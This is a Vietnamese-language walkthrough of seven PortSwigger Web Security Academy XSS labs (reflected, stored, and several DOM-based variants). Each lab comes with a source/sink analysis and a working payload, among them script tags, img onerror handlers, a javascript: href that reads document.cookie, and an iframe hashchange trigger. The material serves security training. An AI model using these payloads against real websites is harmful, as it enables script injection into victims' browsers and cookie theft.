# APPRENTICE
## Bài 1: Reflected XSS into HTML context with nothing encoded

![alt text](images/image-13.png)

Bài lab chứa lỗ hổng reflected XSS trong chức năng `search`, mục tiêu của ta là khai thác để gọi hàm `alert`

Test thử chức năng search ta thấy nó hiện kết quả trả về cùng với dòng chữ X search results for 'ABC' như hình dưới

![alt text](images/image-1.png)

Vậy, input của ta sẽ được trả về hoàn toàn ra giao diện cho ta. Thử với input XSS như sau:
```html
`<script>alert(1)</script>`
```
Kết quả:

![alt text](images/image-2.png)
![alt text](images/image-3.png)

## Bài 2: Stored XSS into HTML context with nothing encoded

![alt text](images/image-4.png)
Bài lab chứa lỗ hổng stored cross-site scripting trong chức năng `comment`, mục tiêu của ta là khai thác để gọi hàm `alert`

Kiểm tra chức năng `comment` ta thấy nó có các mục input như sau:
![alt text](images/image-5.png)

Để test lỗi XSS, ta sẽ dùng payload như bài trên trong tất cả các field input. (Tuy nhiên server chỉ cho phép trên mục comment và name)
```html
`<script>alert(1)</script>`
```

Kết quả:
![alt text](images/image-6.png)
Quay trở về blog, popup hiện lên:
![alt text](images/image-8.png)

## Bài 3: DOM XSS in document.write sink using source location.search

![alt text](images/image-7.png)
Bài lab chưa lỗ hổng DOM-Based XSS trong chức năng search. Khai thác và gọi hàm alert.

- Kiểm tra source code ta thấy đoạn Javascript như sau:
  
![alt text](images/image-9.png)
Đoạn code thực hiện các bước sau:
1. Lấy giá trị tham số `search` từ URL:
```html
window.location.search
```
1. Gán giá trị đó vào biến `query`
2. Nếu `query` tồn tại -> gọi hàm `trackSearch(query)`
3. Hàm `trackSearch` sẽ chèn dữ liệu vào HTML bằng:
```
document.write(...)
```
Source (nguồn dữ liệu):
```html
(new URLSearchParams(window.location.search)).get('search')
```
Sink (điểm nguy hiểm):
```
document.write(...)
```
Để khai thác lỗ hổng, ta có payload:
```
https://0ade00240400e85e8103706300bd00e0.web-security-academy.net/?search="><script>alert(1)</script>
```
trong đó:
- `"` -> đóng attribute src
- `>` -> đóng thẻ `<img>`
- `<script>` -> chèn script độc hại

-> Trình duyệt sẽ thực thi JavaScript
![alt text](images/image-10.png)
- Kết quả:
  
![alt text](images/image-11.png)

## Bài 4: DOM XSS in document.write sink using source location.search inside a select element

![alt text](images/image-14.png)
Bài lab chứa lỗ hổng DOM-Based XSS trong chức năng `stock checker` khi nó sử dụng `document.write` để ghi giá trị tham số (trên URL) vào DOM. Khai thác và gọi hàm `alert`.

Mở source của trang web lên ta thấy phần code chứa lổ hỗng như sau:
![alt text](images/image-15.png)
Nếu trên URL có `storeId` nó sẽ ghi thêm 1 thẻ `option` vào DOM, nếu không thì nó ghi theo mặc định. (Các cửa hàng London, Paris, Milan).

Source (nguồn dữ liệu):
```
(new URLSearchParams(window.location.search)).get('storeId')
```
Sink (điểm nguy hiểm):
```
document.write(...)
```
Chỉ cần thêm url 1 param `storeId` với giá trị là payload XSS escape thẻ option là ta có thể khai thác được.

Ví dụ ta thêm &storeId=test123 thì nó sẽ ghi vào DOM như sau:
![alt text](images/image-16.png)

Chèn thêm payload sau vào URL:
```
&storeId="></select><img src=1 onerror=alert(1)>
```
![alt text](images/image-17.png)
- Kết quả:

![alt text](images/image-18.png)

## Bài 5: DOM XSS in innerHTML sink using source location.search
![alt text](images/image-19.png)
Bài lab chứa lỗi hổng DOM-Based XSS trong chức năng `search`, nó dùng hàm `innerHTML` để thay đổi content của 1 thẻ div dựa theo `search query`. Khai thác và gọi hàm `alert`.

Kiểm tra source code ta thấy đoạn script:
![alt text](images/image-20.png)
Đoạn code trên thực hiện các bước sau:
1. Lấy giá trị tham số `search` từ URL thông qua
```
window.location.search
```
2. Gán giá trị này vào biến `query`
3. Nếu `query` tòn tại, gọi hàm `doSearchQuery`
4. Hàm `doSearchQuery` sẽ chèn giá trị `query` vào phần tử HTML có id là `searchMessage` bằng thuộc tính `innerHTML`

Nội dung thẻ đó như sau:
![alt text](images/image-21.png)

Nội dung input của ta sẽ đc đặt thẳng vào nội dung thẻ span này, ta có thể khai thác trực tiếp mà không cần escape.

Vì innerHTML không chấp nhận thẻ script và cũng không thực thi các sự kiện svg onload, các để exploit là dùng thẻ img hoặc iframe.
```
?search=<img src=1 onerror=alert(1)>
```
![alt text](images/image-22.png)

- Kết quả:

![alt text](images/image-23.png)

## Bài 6: DOM XSS in jQuery anchor href attribute sink using location.search source

![alt text](images/image-24.png)

Bài lab chứa lỗ hổng DOM-based XSS trong chức năng feedback, nó sử dụng hàm chọn `$` của thư viện jQuery để tìm một phần tử liên kết và thay đổi thuộc tính `href` của phần tử đó bằng dữ liệu từ `location.search`. Để giải quyết bài thực hành này, hãy đặt liên kết `back` thành `alert document.cookie`

Đoạn script xử lý của chức năng đó như sau:
```
$(function() {
    $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
});
```
1. Lấy giá trị `returnPath` từ URL
2. Gán giá trị này vào thuộc tính `href` của thẻ có id `backLink`

Source:
```
window.location.search
```
- Dữ liệu được lấy từ query string của URL
-> Người dùng có thể kiểm soát giá trị này

Sink:
$('#backLink').attr("href", user_input)
- Hàm attr() được sử dụng để gán giá trị cho thuộc tính `href`
- Không có cơ chế kiểm tra hoặc lọc dữ liệu đầu vào

-> Ta sẽ sửa lại giá trị tham số là
```
javascript:alert(document.cookie)
```
![alt text](images/image-26.png)
Khi đó trong DOM sẽ thành:
```
<a id="backLink" href="javascript:alert(document.domain)">Back</a>
```
![alt text](images/image-25.png)

- Kết quả:
  
![alt text](images/image-27.png)

## Bài 7: DOM XSS in jQuery selector sink using a hashchange event
![alt text](images/image-28.png)

Bài lab chứa lỗ hổng DOM-based XSS trên trang `home`. Nó sử dụng hàm chọn `$()` của jQuery để tự động cuộn đến một bài viết cụ thể, tiêu đề bài viết được truyền qua thuộc tính `location.hash`. Để giải bài tập này, hãy cung cấp mã khai thác cho nạn nhân, mã này sẽ gọi hàm `print()` trong trình duyệt của họ.

Đoạn script được sử dụng để tự động cuộn (scroll) đến bài viết có tiêu đề phù hợp với giá trị trong URL fragment (location.hash):
```
$(window).on('hashchange', function(){
    var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
    if (post) post.get(0).scrollIntoView();
});
```
- Khi phần `#` trong URL thay đổi (hashchange)
- Ứng dụng sẽ lấy giá trị sau dấu `#`
- Tìm phần tử `<h2>` chứa nội dung tương ứng
- Cuộn trang đến phần tử đó

Source:
```
window.location.hash
```
- Lấy dữ liệu từ URL (sau dấu `#`)
- Người dùng có thể kiểm soát

Sink:
```
$('section.blog-list h2:contains(' + user_input + ')')
```
- Dữ liệu người dùng được chèn trực tiếp vào jQuery selector

Ý tưởng:
1. Tải trang ban đầu
```
https://lab-url/#
```
- Trang được load với hash rỗng
- Chưa có gì xảy ra
2. Kích hoạt `onload`
```
onload = "this.src += '<img src=1 onerror=print()>' "
```
- Khi `iframe` load xong
- URL được đổi thành
```
https://lab-url/#<img src=1 onerror=print()>
```
3. Trigger `hashchange`
- Khi phần # thay đổi
- `hashchange` được kích hoạt
```
$(window).on('hashchange', function(){ ... });
```
4. Dữ liệu được đưa vào jQuery selector
```
$('section.blog-list h2:contains(' + user_input + ')')
```
trong đó:
```
user_input = <img src = 1 onerror=print()>
```
5. Chèn HTML độc hại
- jQuery xử lý input như HTML
- Tạo phần tử `<img src=1 onerror=print()>`
6. Thực thi mã độc
- `src=1` -> Lỗi tải ảnh
- Sự kiện `onerror` được kích hoạt
- Gọi hàm `print()`

![alt text](images/image-30.png)

- Kết quả:
  
![alt text](images/image-31.png)